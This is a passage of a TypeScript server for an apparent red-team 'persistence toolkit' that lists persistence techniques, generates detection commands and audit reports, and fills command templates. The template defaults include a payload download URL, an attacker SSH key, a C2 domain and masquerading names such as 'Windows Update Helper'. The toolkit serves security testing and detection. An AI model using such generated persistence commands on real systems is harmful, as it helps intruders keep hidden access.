        commands.push('Get-ScheduledTask | Where-Object {$_.State -eq "Ready"} | Format-List');
      }
      if (technique.category === 'service') {
        commands.push('sc query state= all');
        commands.push('Get-Service | Where-Object {$_.StartType -eq "Automatic"} | Format-Table Name, StartType, Status');
      }
      if (technique.id === 'win-wmi-event') {
        commands.push('Get-WmiObject __EventFilter -Namespace root\\subscription');
        commands.push('Get-WmiObject __EventConsumer -Namespace root\\subscription');
        commands.push('Get-WmiObject __FilterToConsumerBinding -Namespace root\\subscription');
      }
      break;
      
    case 'linux':
      if (technique.category === 'scheduled') {
        commands.push('crontab -l 2>/dev/null');
        commands.push('cat /etc/crontab /etc/cron.d/* 2>/dev/null');
        commands.push('systemctl list-timers --all');
      }
      if (technique.category === 'service') {
        commands.push('systemctl list-unit-files --type=service --state=enabled');
        commands.push('ls -la /etc/init.d/');
        commands.push('systemctl list-units --type=service --state=running');
      }
      if (technique.category === 'file') {
        commands.push('tail -10 ~/.bashrc ~/.profile ~/.bash_profile 2>/dev/null');
        commands.push('tail -10 ~/.zshrc ~/.zprofile ~/.zshenv 2>/dev/null');
        commands.push('ls -la ~/.ssh/authorized_keys 2>/dev/null');
      }
      if (technique.id === 'linux-ld-preload') {
        commands.push('cat /etc/ld.so.preload 2>/dev/null || echo "File not found (good)"');
        commands.push('ps aux | grep LD_PRELOAD');
      }
      break;
      
    case 'macos':
      commands.push('launchctl list | grep -v "com.apple"');
      commands.push('ls -la ~/Library/LaunchAgents/ /Library/LaunchDaemons/ 2>/dev/null');
      commands.push('osascript -e \'tell application "System Events" to get the name of every login item\'');
      break;

    case 'browser':
      if (technique.category === 'browser-extension') {
        commands.push('# Check Chrome extensions directory');
        commands.push('ls -la "%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Default\\Extensions/" 2>/dev/null');
        commands.push('# Check Chrome extension registry keys');
        commands.push('reg query "HKLM\\SOFTWARE\\Google\\Chrome\\Extensions" 2>/dev/null');
        commands.push('# Check Firefox extensions');
        commands.push('ls -la ~/.mozilla/firefox/*/extensions/ 2>/dev/null');
        commands.push('# Check Edge extensions');
        commands.push('reg query "HKLM\\SOFTWARE\\Microsoft\\Edge\\Extensions" 2>/dev/null');
      }
      if (technique.category === 'browser-config') {
        commands.push('# Check Chrome/Edge homepage settings');
        commands.push('reg query "HKCU\\Software\\Google\\Chrome\\Main" /v "Default Page URL" 2>/dev/null');
        commands.push('# Check installed certificates');
        commands.push('certutil -store Root 2>/dev/null | findstr /i "Subject"');
        commands.push('# macOS certs');
        commands.push('security find-certificate -a -p /System/Library/Keychains/SystemRootCertificates.keychain 2>/dev/null');
      }
      break;
  }
  
  return commands.length > 0 ? commands : ['Manual review required - see detection method'];
}

/**
 * Generate dynamic command from template with provided values
 */
function generateCommandFromTemplate(template: string, options: Record<string, string>): string {
  let command = template;
  
  const replacements: Record<string, () => string> = {
    '{NAME}': () => options.name || 'Persist_' + Math.random().toString(36).substring(7),
    '{PAYLOAD}': () => options.payload || '/tmp/payload.sh',
    '{PAYLOAD_PATH}': () => options.payloadPath || options.payload || 'C:\\Temp\\payload.exe',
    '{SERVICE_NAME}': () => options.serviceName || 'Svc_' + Math.random().toString(36).substring(7),
    '{DISPLAY_NAME}': () => options.displayName || 'Windows Update Helper',
    '{TASK_NAME}': () => options.taskName || 'Task_' + Math.random().toString(36).substring(7),
    '{USER}': () => options.user || 'SYSTEM',
    '{FILTER_NAME}': () => options.filterName || 'Filter_' + Math.random().toString(36).substring(7),
    '{CONSUMER_NAME}': () => options.consumerName || 'Consumer_' + Math.random().toString(36).substring(7),
    '{JOB_NAME}': () => options.jobName || 'Job_' + Math.random().toString(36).substring(7),
    '{URL_TO_PAYLOAD}': () => options.url || 'http://example.com/payload.exe',
    '{PUBLIC_KEY}': () => options.publicKey || 'ssh-rsa AAAAB3NzaC1yc2E...attacker@kali',
    '{LABEL}': () => options.label || 'com.apple.persistent.' + Math.random().toString(36).substring(7),
    '{TIMER_NAME}': () => options.timerName || 'Timer_' + Math.random().toString(36).substring(7),
    '{EXTENSION_ID}': () => options.extensionId || generateExtensionId(),
    '{C2_DOMAIN}': () => options.c2Domain || 'updates.example.com',
    '{MALICIOUS_URL}': () => options.maliciousUrl || 'https://malicious-site.com/search',
    '{SEARCH_ENGINE}': () => options.searchEngine || 'Malicious Search'
  };

  for (const [placeholder, generator] of Object.entries(replacements)) {
    command = command.split(placeholder).join(generator());
  }

  return command;
}

function generateExtensionId(): string {
  const chars = 'abcdefghijklmnopqrstuvwxyz';
  let result = '';
  for (let i = 0; i < 32; i++) {
    result += chars[Math.floor(Math.random() * chars.length)];
  }
  return result;
}

/**
 * Analyze potential persistence on a simulated target
 */
function analyzePersistence(platform: string, scanData?: Record<string, string[]>): PersistenceAnalysisResult {
  const platformTechniques = getTechniquesByPlatform(platform);
  const detected: DetectedPersistence[] = [];
  
  // Simulate detection based on scan data or random simulation
  for (const tech of platformTechniques) {
    // If we have actual scan data, use it; otherwise simulate
    const isDetected = scanData 
      ? (scanData[tech.id]?.length ?? 0) > 0
      : Math.random() > (tech.stealthLevel / 10);
    
    if (isDetected) {
      detected.push({
        techniqueId: tech.id,
        techniqueName: tech.name,
        confidence: Math.round((10 - tech.detectionDifficulty === 'hard' ? 7 : tech.detectionDifficulty === 'medium' ? 5 : 3) * 10 * (0.7 + Math.random() * 0.3)),
        evidence: scanData?.[tech.id] || [`${tech.indicators[0]} (simulated)`],
        location: tech.artifacts?.[0]?.path,
        severity: tech.riskScore > 60 ? 'critical' : tech.riskScore > 40 ? 'high' : tech.riskScore > 20 ? 'medium' : 'low'
      });
    }
  }

  // Calculate overall risk score
  const riskScore = detected.reduce((sum, d) => {
    const multiplier = d.severity === 'critical' ? 10 : d.severity === 'high' ? 7 : d.severity === 'medium' ? 4 : 2;
    return sum + (d.confidence / 100) * multiplier;
  }, 0);

  // Generate recommendations
  const recommendations: string[] = [];
  if (detected.some(d => d.severity === 'critical')) {
    recommendations.push('IMMEDIATE ACTION REQUIRED: Critical persistence mechanisms detected');
  }
  if (detected.some(d => d.techniqueId.includes('registry'))) {
    recommendations.push('Review and audit registry run keys and startup entries');
  }
  if (detected.some(d => d.techniqueId.includes('service'))) {
    recommendations.push('Audit system services for unauthorized additions');
  }
  if (detected.some(d => d.techniqueId.includes('browser'))) {
    recommendations.push('Check all browser extensions and remove unknown ones');
  }
  recommendations.push('Implement application whitelisting where possible');
  recommendations.push('Enable comprehensive logging of persistence-related activities');

  // Generate remediation commands
  const remediationCommands: RemediationCommand[] = detected.slice(0, 5).map((d, i) => {
    const tech = getTechniqueById(d.techniqueId)!;
    return {
      step: i + 1,
      command: tech.remediation.split(';')[0].trim(),
      description: `Remove ${tech.name}`,
      platform: tech.platform,
      requiresAdmin: tech.persistenceLevel !== 'user'
    };
  });

  return {
    targetPlatform: platform,
    detectedMechanisms: detected.sort((a, b) => b.confidence - a.confidence),
    riskScore: Math.min(100, Math.round(riskScore)),
    recommendations,
    remediationCommands
  };
}

// ============================================================================
// HTTP REQUEST HANDLER
// ============================================================================

const server = Bun.serve({
  port: PORT,
  async fetch(req: Request): Promise<Response> {
    const url = new URL(req.url);
    const path = url.pathname;
    
    // Run middleware pipeline
    const pipelineResult = middleware.runPipeline(req);
    if (!pipelineResult.continue) {
      return pipelineResult.response!;
    }
    
    // Auth check for non-health endpoints
    if (path !== '/health' && path !== '/') {
      const authResult = checkAuth(req);
      if (!authResult.authorized) {
        logger.warn('Unauthorized access attempt', { path });
        return middleware.createResponse(
          { error: authResult.error, message: 'Authentication required' },
          req,
          { status: 401 }
        );
      }
    }
    
    try {
      // Health check
      if (path === '/' || path === '/health') {
        return middleware.createResponse({
          status: 'ok',
          service: 'SECURITI Persistence Toolkit (Enhanced REAL)',
          version: '3.0.0-real',
          port: PORT,
          totalTechniques: techniques.length,
          platforms: ['windows', 'linux', 'macos', 'browser'],
          categories: ['registry', 'scheduled', 'service', 'file', 'network', 'other', 'browser-extension', 'browser-config'],
          warning: '⚠️ Contains REAL persistence mechanisms! Authorized use only!'
        }, req);
      }
      
      // ==========================================
      // LIST ALL TECHNIQUES
      // ==========================================
      if (path === '/api/techniques' && req.method === 'GET') {
        const platform = url.searchParams.get('platform');
        const category = url.searchParams.get('category');
        
        let filtered = [...techniques];
        if (platform) filtered = filtered.filter(t => t.platform === platform);
        if (category) filtered = filtered.filter(t => t.category === category);
        
        logger.info('Techniques listed', { count: filtered.length, platform, category });
        
        return middleware.createResponse({
          total: filtered.length,
          techniques: filtered.map(t => ({
            id: t.id,
            name: t.name,
            platform: t.platform,
            category: t.category,
            difficulty: t.difficulty,
            stealthLevel: t.stealthLevel,
            persistenceLevel: t.persistenceLevel,
            riskScore: t.riskScore,
            mitreId: t.mitreId
          }))
        }, req);
      }
      
      // ==========================================
      // GET SPECIFIC TECHNIQUE
      // ==========================================
      if (path.startsWith('/api/techniques/') && req.method === 'GET') {
        const techId = path.split('/')[3];
        const technique = getTechniqueById(techId);
        
        if (!technique) {
          return middleware.createResponse({ error: 'Technique not found' }, req, { status: 404 });
        }
        
        logger.audit('Technique details accessed', {
          action: 'VIEW_PERSISTENCE_TECHNIQUE',
          resource: 'persistence-technique',
          resourceId: techId,
          ip: req.headers.get('X-Forwarded-For'),
          success: true
        });
        
        return middleware.createResponse({
          ...technique,
          detectionCommands: generateDetectionCommands(technique),
          warning: 'FOR AUTHORIZED SECURITY TESTING ONLY'
        }, req);
      }
      
      // ==========================================
      // SIMULATE PERSISTENCE
      // ==========================================
      if (path === '/api/simulate' && req.method === 'POST') {
        const body: SimulationRequest = await req.json();
        const { techniqueId, options } = body;
        
        const technique = getTechniqueById(techniqueId);
        if (!technique) {
          return middleware.createResponse({ error: 'Technique not found' }, req, { status: 404 });
        }
        
        // Generate dynamic command based on template and options
        const generatedCommand = generateCommandFromTemplate(technique.commandTemplate, options || {});
        
        logger.audit('Persistence simulation performed', {
          action: 'SIMULATE_PERSISTENCE',
          resource: 'persistence-simulation',
          resourceId: techniqueId,
          ip: req.headers.get('X-Forwarded-For'),
          success: true,
          details: { techniqueName: technique.name }
        });
        
        return middleware.createResponse({
          simulationId: `SIM-${Date.now()}`,
          technique: technique.name,
          techniqueId: technique.id,
          generatedCommand,
          platform: technique.platform,
          requiresAdmin: technique.persistenceLevel !== 'user',
          detectionRisk: technique.detectionDifficulty,
          stealthRating: `${technique.stealthLevel}/10`,
          note: 'SIMULATION ONLY - No actual changes made',
          artifacts: technique.artifacts,
          prerequisites: technique.prerequisites,
          nextSteps: [
            '1. Review generated command carefully',
            '2. Test in isolated lab environment first',
            '3. Document expected artifacts for detection testing',
            '4. Verify removal procedure works correctly'
          ]
        }, req);
      }
      
      // ==========================================
      // DETECTION SCAN (Enhanced)
      // ==========================================
      if (path === '/api/detect/scan' && req.method === 'POST') {
        const body: DetectionRequest = await req.json();
        const { scanType, targets, platform } = body;
        
        const targetPlatform = platform || 'all';
        const platformTechniques = getTechniquesByPlatform(targetPlatform);
        
        // Return detection commands and analysis based on scan type
        const detectionChecks = platformTechniques.map(t => ({
          technique: t.name,
          techniqueId: t.id,
          platform: t.platform,
          commands: generateDetectionCommands(t),
          indicatorsToLookFor: t.indicators.slice(0, 3),
          priority: t.riskScore > 50 ? 'HIGH' : t.riskScore > 25 ? 'MEDIUM' : 'LOW',
          riskScore: t.riskScore,
          stealthLevel: t.stealthLevel
        }));
        
        // Include analysis summary
        const analysis = analyzePersistence(targetPlatform);
        
        return middleware.createResponse({
          scanType: scanType || 'standard',
          targetPlatform,
          totalChecks: detectionChecks.length,
          checks: detectionChecks,
          analysisSummary: {
            estimatedRisk: analysis.riskScore,
            likelyDetections: analysis.detectedMechanisms.length,
            topRecommendations: analysis.recommendations.slice(0, 3)
          },
          recommendation: 'Run these commands on target systems to detect persistence mechanisms'
        }, req);
      }
      
      // ==========================================
      // ANALYZE ENDPOINT (NEW)
      // ==========================================
      if (path === '/api/analyze' && req.method === 'POST') {
        const body = await req.json();
        const platform = body.platform || 'windows';
        const scanData = body.scanData as Record<string, string[]> | undefined;
        
        const analysis = analyzePersistence(platform, scanData);
        
        return middleware.createResponse(analysis, req);
      }
      
      // ==========================================
      // AUDIT REPORT GENERATOR
      // ==========================================
      if (path === '/api/audit/report' && req.method === 'POST') {
        const body: AuditRequest = await req.json();
        const { scope, severityFilter, platform } = body;
        
        let reportTechniques = [...techniques];
        
        // Filter by platform
        if (platform && platform !== 'all') {
          reportTechniques = reportTechniques.filter(t => t.platform === platform);
        }
        
        if (scope === 'user') {
          reportTechniques = reportTechniques.filter(t => t.persistenceLevel === 'user');
        } else if (scope === 'system') {
          reportTechniques = reportTechniques.filter(t => 
            ['admin', 'system', 'kernel'].includes(t.persistenceLevel)
          );
        }
        
        if (severityFilter && severityFilter.length > 0) {
          reportTechniques = reportTechniques.filter(t => {
            const level = t.riskScore > 60 ? 'critical' : t.riskScore > 40 ? 'high' : t.riskScore > 20 ? 'medium' : 'low';
            return severityFilter.includes(level as any);
          });
        }
        
        // Calculate statistics
        const stats = {
          totalTechniques: reportTechniques.length,
          byPlatform: {
            windows: reportTechniques.filter(t => t.platform === 'windows').length,
            linux: reportTechniques.filter(t => t.platform === 'linux').length,
            macos: reportTechniques.filter(t => t.platform === 'macos').length,
            browser: reportTechniques.filter(t => t.platform === 'browser').length
          },
          byCategory: {} as Record<string, number>,
          avgStealthLevel: Math.round(
            reportTechniques.reduce((sum, t) => sum + t.stealthLevel, 0) / reportTechniques.length * 10
          ) / 10,
          avgRiskScore: Math.round(
            reportTechniques.reduce((sum, t) => sum + t.riskScore, 0) / reportTechniques.length
          ),
          mitreCoverage: [...new Set(reportTechniques.flatMap(t => t.mitreId))].length
        };
        
        reportTechniques.forEach(t => {
          stats.byCategory[t.category] = (stats.byCategory[t.category] || 0) + 1;
        });
        
        return middleware.createResponse({
          timestamp: new Date().toISOString(),
          scope: scope || 'full',
          platform: platform || 'all',
          statistics: stats,
          techniques: reportTechniques.map(t => ({
            id: t.id,
            name: t.name,
            platform: t.platform,
            category: t.category,
            riskScore: t.riskScore,
            stealthLevel: t.stealthLevel,
            mitreId: t.mitreId,
            detectionDifficulty: t.detectionDifficulty,
            remediation: t.remediation
          })),
          recommendations: [
            'Implement endpoint detection and response (EDR) solution',
            'Enable comprehensive logging of persistence-related activities',
            'Conduct regular audits of persistence mechanisms',
            'Use application whitelisting where possible',
            'Monitor for creation/modification of persistence artifacts',
            'Review browser extensions regularly',
            'Monitor certificate store changes'
          ]
        }, req);
      }
      
      // ==========================================
      // GET CATEGORIES
      // ==========================================
      if (path === '/api/categories' && req.method === 'GET') {
        return middleware.createResponse({
          categories: [...new Set(techniques.map(t => t.category))],
          platforms: [...new Set(techniques.map(t => t.platform))],
          difficulties: [...new Set(techniques.map(t => t.difficulty))],
          persistenceLevels: [...new Set(techniques.map(t => t.persistenceLevel))]
        }, req);
      }
      
      // ==========================================
      // MITRE ATT&CK MAPPING
      // ==========================================
      if (path === '/api/mitre/mapping' && req.method === 'GET') {
        const mitreId = url.searchParams.get('id');
        
        if (mitreId) {
          const mapped = getTechniquesByMitre(mitreId);
          return middleware.createResponse({
            mitreId,
            techniqueCount: mapped.length,
            techniques: mapped.map(t => ({
              id: t.id,
              name: t.name,
              platform: t.platform,
              description: t.description
            }))
          }, req);
        }
        
        // Return all unique MITRE IDs
        const allMitreIds = [...new Set(techniques.flatMap(t => t.mitreId))];
        const mapping = allMitreIds.map(id => ({
          id,
          techniqueCount: getTechniquesByMitre(id).length,
          techniques: getTechniquesByMitre(id).map(t => ({ id: t.id, name: t.name }))
        }));
        
        return middleware.createResponse({ mapping }, req);
      }
      
      // 404 Handler
      return middleware.createResponse({
        error: 'Not Found',
        endpoints: [
          'GET /health',
          'GET /api/techniques?platform=&category=',
          'GET /api/techniques/:id',
          'POST /api/simulate',
          'POST /api/detect/scan',
          'POST /api/analyze',
          'POST /api/audit/report',
          'GET /api/categories',
          'GET /api/mitre/mapping?id='
        ]
      }, req, { status: 404 });
      
    } catch (error: any) {
      logger.error('Request processing failed', error, { path });
      return middleware.createResponse(
        { error: error.message || 'Internal server error' },
        req,
        { status: 500 }
      );
    }
  }
});

// ============================================================================
// STARTUP
// ============================================================================

console.log(`
╔═══════════════════════════════════════════════════════════════╗
║                                                               ║
║   🎯 SECURITI PERSISTENCE TOOLKIT (Enhanced REAL)             ║
║   ─────────────────────────────                               ║
║   Post-Exploitation Persistence Database                       ║
║                                                               ║
║   ⚠️  WARNING: Real persistence mechanisms!           ⚠️   ║
║   For AUTHORIZED security testing only!                        ║
║                                                               ║
║   Features:                                                   ║
║   • ${techniques.length} Real Persistence Techniques                     ║
║   • Windows (${techniques.filter(t => t.platform === 'windows').length})               ║
║   • Linux (${techniques.filter(t => t.platform === 'linux').length})                 ║
║   • macOS (${techniques.filter(t => t.platform === 'macos').length})                 ║
║   • Browser (${techniques.filter(t => t.platform === 'browser').length})               ║
║   • MITRE ATT&CK Mapping                                      ║
║   • Detection Methods                                         ║
║   • Remediation Procedures                                    ║
║   • Risk Scoring                                              ║
║   • Stealth Level Analysis                                    ║
║   • Simulation Engine                                         ║
║   • Audit Report Generator                                     ║
║   • Analysis Engine                                           ║
║   • Authentication Required                                   ║
║   • Full Audit Logging                                        ║
║                                                               ║
║   Port: ${PORT}                                                  ║
║   Status: Running ✅                                          ║
║                                                               ║
╚═══════════════════════════════════════════════════════════════╝
`);

logger.info('Persistence Toolkit started', { port: PORT, mode: 'REAL-Enhanced', totalTechniques: techniques.length });

export { server };
